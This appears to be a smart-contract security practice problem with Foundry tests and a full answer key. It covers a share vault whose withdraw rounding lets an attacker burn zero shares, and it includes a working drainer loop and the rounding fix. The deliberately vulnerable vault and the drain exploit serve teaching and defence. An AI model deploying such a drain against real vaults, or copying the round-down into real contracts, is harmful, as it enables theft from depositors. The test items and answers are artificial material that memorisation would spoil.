# Problem 1305: Rounding in the User's Favour, Free Withdrawals Drain a Vault (Exploit, then Fix)

- **Difficulty:** Hard
- **Topics:** share-vault maths, rounding direction (`floor` vs `ceil`), withdraw burning zero shares, `Math.mulDiv`, repeated small calls, Foundry exploit and fuzz tests
- **Source:** Original · [EIP-4626: Tokenized Vaults (security considerations)](https://eips.ethereum.org/EIPS/eip-4626), [OpenZeppelin: ERC-4626](https://docs.openzeppelin.com/contracts/5.x/erc4626), [BlockSec: Bunni incident analysis](https://blocksec.com/blog/bunni-incident-repeated-small-withdrawals-compound-a-rounding-error-into-an-8.4m-drain)

## Real-world context

**From interviews:** the application challenge for a security researcher at OtterSec asks candidates to find a `tx.value` and `tx.data` that do not revert on a deployed contract, and tells them "Please use Foundry or similar tools to run local tests." ([OtterSec: Security Researcher application challenge](https://osec.io/careers/security-researcher)).

Share and rounding maths is where vault and lending-pool reviews spend their time: every conversion
must round against the user. A researcher proves a wrong direction with a Foundry loop that shows
the vault emptying, and the same loop then runs against the fixed code as a regression test.

## Problem

A vault turns deposited `asset` tokens into shares. Shares have no decimals and the first deposit
mints `assets / 1 ether` of them, so a share is a coarse unit: with deposits of 1 token each, one
share is worth `totalAssets / totalSupply`, about `10**18` asset units. The conversions must always
round in favour of the vault, as EIP-4626 requires: shares minted for a deposit round **down**,
assets paid for a redeem round **down**, and shares burned for a withdrawal of exact assets round
**up**.

`VulnerableVault1305` (given) gets the last one wrong:

```text
function previewWithdraw(uint256 assets) public view returns (uint256) {
    return assets * totalSupply / totalAssets();     // rounds DOWN: the user burns too few shares
}
```

`withdraw(assets, receiver)` burns `previewWithdraw(assets)` shares from the caller, then sends
`assets` to `receiver`. While `assets < totalAssets / totalSupply` the product is below one share, the
division returns **0** and the withdrawal burns nothing: it costs no shares, so the caller does not
even need to own a share. Each call takes just under the price of one share, and because the
total assets shrink while the supply stays, the attacker can keep going until almost nothing is left.
The same class, a round-down in the withdraw path made harmful by repeating tiny withdrawals on a
small balance, was the root cause of the Bunni V2 loss of about 8.4 million dollars in September
2025 (BlockSec's analysis). Code and amounts here are simplified.

**Part 1, the exploit.** Write `Drainer1305.drain(vault, receiver)`. While `vault.totalAssets()` is
greater than `vault.totalSupply()`, it calls `vault.withdraw(assets, receiver)` with
`assets = (vault.totalAssets() - 1) / vault.totalSupply()`, the largest amount that still burns zero
shares. It counts the calls and adds up the assets, and returns `(calls, stolen)`. It does not catch
errors.

**Part 2, the fix.** `SafeVault1305` starts as a copy of the vulnerable vault. Fix the rounding of
`previewWithdraw(assets)`: it must return `assets * totalSupply / totalAssets()` **rounded up**
(`Math.Rounding.Ceil`). With that fix a withdrawal of any positive amount burns at least one share,
so the drainer's first call reverts with `InsufficientShares(0, 1)`, and an honest user who withdraws
an exact amount pays for it with whole shares.

`asset` (a mintable `MockWeth1305`), `deposit`, `redeem`, `previewDeposit`, `previewRedeem`, the
errors and the `IVault1305` interface are given.

## Examples

```text
alice, bob and carol deposit 1 ETH each: totalSupply = 3, totalAssets = 3 ETH
  VulnerableVault1305: drain(vault, mallory) -> (104, 2_999_999_999_999_999_997)
                       mallory owns no shares, no share was burned; the vault keeps 3 wei
                       for 3 live shares; alice's redeem(1) pays 1 wei
  SafeVault1305:       drain(...) -> revert InsufficientShares(0, 1)
                       previewWithdraw(1) = 1, previewWithdraw(1 ether) = 1, previewWithdraw(1 ether + 1) = 2
                       alice withdraws 0.4 ether: she receives 0.4 ether and burns her whole share
```

## Constraints

- Amounts in the tests stay below 2^128, so no product overflows. `totalSupply` is never zero when
  `drain` runs.

## Hints

1. What does `assets * totalSupply / totalAssets()` return when `assets * totalSupply` is smaller
   than `totalAssets()`? And who is hurt by a withdrawal that burns nothing?
2. `assets = (totalAssets - 1) / totalSupply` is the largest value with
   `assets * totalSupply < totalAssets`.
3. `Math.mulDiv(x, y, denominator, Math.Rounding.Ceil)` multiplies and divides with a rounding
   direction and without overflow in the intermediate product.

## Starter code

Write your code in [`solidity/src/practice/p1305_rounding_direction_drain.sol`](../solidity/src/practice/p1305_rounding_direction_drain.sol) (replace every `revert("Write your solution here");`, keep the tests unchanged), then run:

```bash
cd solidity
forge test --match-path src/practice/p1305_rounding_direction_drain.sol -vv
```

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {SafeERC20} from "@openzeppelin/contracts/token/ERC20/utils/SafeERC20.sol";
import {Math} from "@openzeppelin/contracts/utils/math/Math.sol";

interface IVault1305 {
    function totalAssets() external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function deposit(uint256 assets) external returns (uint256 shares);
    function withdraw(uint256 assets, address receiver) external returns (uint256 shares);
}

/// Given: the vault asset (18 decimals, free `mint`).
contract MockWeth1305 is ERC20 {
    constructor() ERC20("Mock WETH", "mWETH") {}

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }
}

/// Given: `previewWithdraw` rounds down, so a small withdrawal burns zero shares.
contract VulnerableVault1305 {
    using SafeERC20 for IERC20;

    error ZeroShares();
    error InsufficientShares(uint256 have, uint256 need);

    uint256 public constant SHARE_UNIT = 1 ether;

    IERC20 public immutable asset;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;

    constructor(IERC20 asset_) {
        asset = asset_;
    }

    function totalAssets() public view returns (uint256) {
        return asset.balanceOf(address(this));
    }

    function previewDeposit(uint256 assets) public view returns (uint256) {
        return totalSupply == 0 ? assets / SHARE_UNIT : assets * totalSupply / totalAssets();
    }

    function previewWithdraw(uint256 assets) public view returns (uint256) {
        return assets * totalSupply / totalAssets();
    }

    function previewRedeem(uint256 shares) public view returns (uint256) {
        return shares * totalAssets() / totalSupply;
    }

    function deposit(uint256 assets) external returns (uint256 shares) {
        shares = previewDeposit(assets);
        if (shares == 0) revert ZeroShares();
        balanceOf[msg.sender] += shares;
        totalSupply += shares;
        asset.safeTransferFrom(msg.sender, address(this), assets);
    }

    function withdraw(uint256 assets, address receiver) external returns (uint256 shares) {
        shares = previewWithdraw(assets);
        uint256 have = balanceOf[msg.sender];
        if (have < shares) revert InsufficientShares(have, shares);
        balanceOf[msg.sender] = have - shares;
        totalSupply -= shares;
        asset.safeTransfer(receiver, assets);
    }

    function redeem(uint256 shares, address receiver) external returns (uint256 assets) {
        uint256 have = balanceOf[msg.sender];
        if (have < shares) revert InsufficientShares(have, shares);
        assets = previewRedeem(shares);
        balanceOf[msg.sender] = have - shares;
        totalSupply -= shares;
        asset.safeTransfer(receiver, assets);
    }
}

/// Fix: `previewWithdraw` rounds up (the starter keeps the round-down).
contract SafeVault1305 {
    using SafeERC20 for IERC20;

    error ZeroShares();
    error InsufficientShares(uint256 have, uint256 need);

    uint256 public constant SHARE_UNIT = 1 ether;

    IERC20 public immutable asset;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;

    constructor(IERC20 asset_) {
        asset = asset_;
    }

    function totalAssets() public view returns (uint256) {
        return asset.balanceOf(address(this));
    }

    function previewDeposit(uint256 assets) public view returns (uint256) {
        return totalSupply == 0 ? assets / SHARE_UNIT : assets * totalSupply / totalAssets();
    }

    function previewWithdraw(uint256 assets) public view returns (uint256) {
        return assets * totalSupply / totalAssets();
    }

    function previewRedeem(uint256 shares) public view returns (uint256) {
        return shares * totalAssets() / totalSupply;
    }

    function deposit(uint256 assets) external returns (uint256 shares) {
        shares = previewDeposit(assets);
        if (shares == 0) revert ZeroShares();
        balanceOf[msg.sender] += shares;
        totalSupply += shares;
        asset.safeTransferFrom(msg.sender, address(this), assets);
    }

    function withdraw(uint256 assets, address receiver) external returns (uint256 shares) {
        shares = previewWithdraw(assets);
        uint256 have = balanceOf[msg.sender];
        if (have < shares) revert InsufficientShares(have, shares);
        balanceOf[msg.sender] = have - shares;
        totalSupply -= shares;
        asset.safeTransfer(receiver, assets);
    }

    function redeem(uint256 shares, address receiver) external returns (uint256 assets) {
        uint256 have = balanceOf[msg.sender];
        if (have < shares) revert InsufficientShares(have, shares);
        assets = previewRedeem(shares);
        balanceOf[msg.sender] = have - shares;
        totalSupply -= shares;
        asset.safeTransfer(receiver, assets);
    }
}

/// Exploit: withdraw the largest amount that burns zero shares, again and again.
contract Drainer1305 {
    function drain(IVault1305 vault, address receiver) external returns (uint256 calls, uint256 stolen) {
        revert("Write your solution here");
    }
}
```

## Tests

<details>
<summary>Show the tests used to check your solution</summary>

```solidity
contract RoundingDrainTest1305 is Test {
    MockWeth1305 internal weth;
    VulnerableVault1305 internal vulnerable;
    SafeVault1305 internal safe;
    Drainer1305 internal drainer;
    address internal alice = makeAddr("alice");
    address internal bob = makeAddr("bob");
    address internal carol = makeAddr("carol");
    address internal mallory = makeAddr("mallory");

    function setUp() public {
        weth = new MockWeth1305();
        vulnerable = new VulnerableVault1305(IERC20(address(weth)));
        safe = new SafeVault1305(IERC20(address(weth)));
        drainer = new Drainer1305();
    }

    function _deposit(address vault, address user, uint256 assets) internal {
        weth.mint(user, assets);
        vm.startPrank(user);
        weth.approve(vault, assets);
        IVault1305(vault).deposit(assets);
        vm.stopPrank();
    }

    /// alice, bob and carol deposit 1 ether each: 3 shares backed by 3 ether.
    function _seed(address vault) internal {
        _deposit(vault, alice, 1 ether);
        _deposit(vault, bob, 1 ether);
        _deposit(vault, carol, 1 ether);
    }

    function test_free_withdrawals_empty_the_vulnerable_vault_without_a_single_share() public {
        _seed(address(vulnerable));
        assertEq(vulnerable.totalSupply(), 3);
        assertEq(vulnerable.totalAssets(), 3 ether);

        (uint256 calls, uint256 stolen) = drainer.drain(IVault1305(address(vulnerable)), mallory);

        assertEq(calls, 104);
        assertEq(stolen, 3 ether - 3);
        assertEq(weth.balanceOf(mallory), 3 ether - 3);
        assertEq(vulnerable.totalAssets(), 3);
        assertEq(vulnerable.totalSupply(), 3);
        assertEq(vulnerable.balanceOf(address(drainer)), 0);
    }

    function test_the_honest_shareholders_are_left_with_worthless_shares() public {
        _seed(address(vulnerable));
        drainer.drain(IVault1305(address(vulnerable)), mallory);

        vm.prank(alice);
        uint256 paid = vulnerable.redeem(1, alice);

        assertEq(paid, 1);
        assertEq(weth.balanceOf(alice), 1);
        assertEq(vulnerable.totalAssets(), 2);
    }

    function test_the_safe_vault_rejects_the_same_drain_with_the_exact_error() public {
        _seed(address(safe));

        vm.expectRevert(abi.encodeWithSelector(SafeVault1305.InsufficientShares.selector, 0, 1));
        drainer.drain(IVault1305(address(safe)), mallory);

        assertEq(safe.totalAssets(), 3 ether);
        assertEq(safe.totalSupply(), 3);
        assertEq(weth.balanceOf(mallory), 0);
    }

    function test_previewWithdraw_rounds_up_and_the_other_conversions_round_down() public {
        _seed(address(safe));
        assertEq(safe.previewWithdraw(1), 1);
        assertEq(safe.previewWithdraw(1 ether), 1);
        assertEq(safe.previewWithdraw(1 ether + 1), 2);
        assertEq(safe.previewWithdraw(3 ether), 3);
        assertEq(safe.previewDeposit(1.5 ether), 1);
        assertEq(safe.previewRedeem(1), 1 ether);

        // 1 ether of yield arrives as a plain transfer: a share is now worth 1.333... ether
        weth.mint(address(safe), 1 ether);
        assertEq(safe.previewWithdraw(1_333_333_333_333_333_333), 1);
        assertEq(safe.previewWithdraw(1_333_333_333_333_333_334), 2);
        assertEq(safe.previewRedeem(1), 1_333_333_333_333_333_333);
        assertEq(safe.previewDeposit(4 ether), 3);
    }

    function test_a_partial_withdrawal_burns_a_whole_share_and_an_exact_one_pays_in_full() public {
        _seed(address(safe));

        vm.prank(alice);
        uint256 burned = safe.withdraw(0.4 ether, alice);
        assertEq(burned, 1);
        assertEq(weth.balanceOf(alice), 0.4 ether);
        assertEq(safe.balanceOf(alice), 0);

        vm.prank(alice);
        vm.expectRevert(abi.encodeWithSelector(SafeVault1305.InsufficientShares.selector, 0, 1));
        safe.withdraw(1, alice);

        // 2.6 ether are left for the two remaining shares
        assertEq(safe.totalAssets(), 2.6 ether);
        vm.prank(bob);
        assertEq(safe.redeem(1, bob), 1.3 ether);
        assertEq(safe.previewWithdraw(1.3 ether), 1);
        vm.prank(carol);
        assertEq(safe.withdraw(1.3 ether, carol), 1);
        assertEq(weth.balanceOf(carol), 1.3 ether);
        assertEq(safe.totalAssets(), 0);
    }

    function testFuzz_the_drain_leaves_at_most_one_wei_per_share(uint8 holders) public {
        uint256 n = bound(holders, 2, 6);
        for (uint256 i = 0; i < n; i++) {
            _deposit(address(vulnerable), address(uint160(0x1000 + i)), 1 ether);
        }
        assertEq(vulnerable.totalSupply(), n);

        (uint256 calls, uint256 stolen) = drainer.drain(IVault1305(address(vulnerable)), mallory);

        assertGt(calls, 50);
        assertEq(vulnerable.totalSupply(), n);
        assertLe(vulnerable.totalAssets(), n);
        assertEq(stolen, n * 1 ether - vulnerable.totalAssets());
        assertEq(weth.balanceOf(mallory), stolen);
    }

    function testFuzz_a_withdrawal_never_pays_more_than_the_burned_shares_are_worth(uint256 assets, uint256 yield_)
        public
    {
        _seed(address(safe));
        weth.mint(address(safe), bound(yield_, 0, 10 ether));
        uint256 supplyBefore = safe.totalSupply();
        uint256 assetsBefore = safe.totalAssets();
        assets = bound(assets, 1, safe.previewRedeem(1));

        vm.prank(alice);
        uint256 burned = safe.withdraw(assets, alice);

        assertGe(burned, 1);
        assertGe(burned * assetsBefore, assets * supplyBefore);
        assertEq(weth.balanceOf(alice), assets);
    }
}
```

</details>

## Answer

<details>
<summary>Show the answer</summary>

**Idea:** the vault's accounting says "a share is worth `totalAssets / totalSupply`", so every
conversion has to be rounded so that the vault never pays out more than the shares that were burned
are worth. Burning too few shares on a withdrawal breaks that in the user's favour: the shortfall
comes out of every other shareholder. When one share is worth many asset units the shortfall of a
single call is large, and the attacker repeats the call: each one removes `1 / totalSupply` of what
is left, so the vault is emptied geometrically (104 calls for three shares worth 1 ETH each). Rounding
the burned shares up makes the smallest withdrawal cost one whole share, which a stranger does not
have, and an honest user pays at most one extra share per call, which is the price of coarse shares.

**Solidity concepts:**

- Integer division rounds down; `Math.mulDiv(x, y, d, Math.Rounding.Ceil)` rounds up
  ([OpenZeppelin Math](https://docs.openzeppelin.com/contracts/5.x/api/utils#Math)).
- EIP-4626 requires `previewWithdraw` and `previewMint` to round up, and `previewDeposit` and
  `previewRedeem` to round down ([EIP-4626](https://eips.ethereum.org/EIPS/eip-4626)).
- Foundry fuzz tests take arguments; `bound(x, min, max)` keeps them in range, and `deal`-style
  helpers or `mint` on a mock token set up balances.
- A loop in a contract runs in one transaction, so an attack made of many small steps is as easy
  to send as a single call.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {SafeERC20} from "@openzeppelin/contracts/token/ERC20/utils/SafeERC20.sol";
import {Math} from "@openzeppelin/contracts/utils/math/Math.sol";

interface IVault1305 {
    function totalAssets() external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function deposit(uint256 assets) external returns (uint256 shares);
    function withdraw(uint256 assets, address receiver) external returns (uint256 shares);
}

/// Given: the vault asset (18 decimals, free `mint`).
contract MockWeth1305 is ERC20 {
    constructor() ERC20("Mock WETH", "mWETH") {}

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }
}

/// Given: `previewWithdraw` rounds down, so a small withdrawal burns zero shares.
contract VulnerableVault1305 {
    using SafeERC20 for IERC20;

    error ZeroShares();
    error InsufficientShares(uint256 have, uint256 need);

    uint256 public constant SHARE_UNIT = 1 ether;

    IERC20 public immutable asset;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;

    constructor(IERC20 asset_) {
        asset = asset_;
    }

    function totalAssets() public view returns (uint256) {
        return asset.balanceOf(address(this));
    }

    function previewDeposit(uint256 assets) public view returns (uint256) {
        return totalSupply == 0 ? assets / SHARE_UNIT : assets * totalSupply / totalAssets();
    }

    function previewWithdraw(uint256 assets) public view returns (uint256) {
        return assets * totalSupply / totalAssets();
    }

    function previewRedeem(uint256 shares) public view returns (uint256) {
        return shares * totalAssets() / totalSupply;
    }

    function deposit(uint256 assets) external returns (uint256 shares) {
        shares = previewDeposit(assets);
        if (shares == 0) revert ZeroShares();
        balanceOf[msg.sender] += shares;
        totalSupply += shares;
        asset.safeTransferFrom(msg.sender, address(this), assets);
    }

    function withdraw(uint256 assets, address receiver) external returns (uint256 shares) {
        shares = previewWithdraw(assets);
        uint256 have = balanceOf[msg.sender];
        if (have < shares) revert InsufficientShares(have, shares);
        balanceOf[msg.sender] = have - shares;
        totalSupply -= shares;
        asset.safeTransfer(receiver, assets);
    }

    function redeem(uint256 shares, address receiver) external returns (uint256 assets) {
        uint256 have = balanceOf[msg.sender];
        if (have < shares) revert InsufficientShares(have, shares);
        assets = previewRedeem(shares);
        balanceOf[msg.sender] = have - shares;
        totalSupply -= shares;
        asset.safeTransfer(receiver, assets);
    }
}

/// Fix: `previewWithdraw` rounds up (the starter keeps the round-down).
contract SafeVault1305 {
    using SafeERC20 for IERC20;

    error ZeroShares();
    error InsufficientShares(uint256 have, uint256 need);

    uint256 public constant SHARE_UNIT = 1 ether;

    IERC20 public immutable asset;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;

    constructor(IERC20 asset_) {
        asset = asset_;
    }

    function totalAssets() public view returns (uint256) {
        return asset.balanceOf(address(this));
    }

    function previewDeposit(uint256 assets) public view returns (uint256) {
        return totalSupply == 0 ? assets / SHARE_UNIT : assets * totalSupply / totalAssets();
    }

    function previewWithdraw(uint256 assets) public view returns (uint256) {
        return Math.mulDiv(assets, totalSupply, totalAssets(), Math.Rounding.Ceil);
    }

    function previewRedeem(uint256 shares) public view returns (uint256) {
        return shares * totalAssets() / totalSupply;
    }

    function deposit(uint256 assets) external returns (uint256 shares) {
        shares = previewDeposit(assets);
        if (shares == 0) revert ZeroShares();
        balanceOf[msg.sender] += shares;
        totalSupply += shares;
        asset.safeTransferFrom(msg.sender, address(this), assets);
    }

    function withdraw(uint256 assets, address receiver) external returns (uint256 shares) {
        shares = previewWithdraw(assets);
        uint256 have = balanceOf[msg.sender];
        if (have < shares) revert InsufficientShares(have, shares);
        balanceOf[msg.sender] = have - shares;
        totalSupply -= shares;
        asset.safeTransfer(receiver, assets);
    }

    function redeem(uint256 shares, address receiver) external returns (uint256 assets) {
        uint256 have = balanceOf[msg.sender];
        if (have < shares) revert InsufficientShares(have, shares);
        assets = previewRedeem(shares);
        balanceOf[msg.sender] = have - shares;
        totalSupply -= shares;
        asset.safeTransfer(receiver, assets);
    }
}

/// Exploit: withdraw the largest amount that burns zero shares, again and again.
contract Drainer1305 {
    function drain(IVault1305 vault, address receiver) external returns (uint256 calls, uint256 stolen) {
        while (vault.totalAssets() > vault.totalSupply()) {
            uint256 assets = (vault.totalAssets() - 1) / vault.totalSupply();
            vault.withdraw(assets, receiver);
            calls++;
            stolen += assets;
        }
    }
}
```

Full tested solution: [`solidity/src/solutions/p1305_rounding_direction_drain.sol`](../solidity/src/solutions/p1305_rounding_direction_drain.sol)

</details>
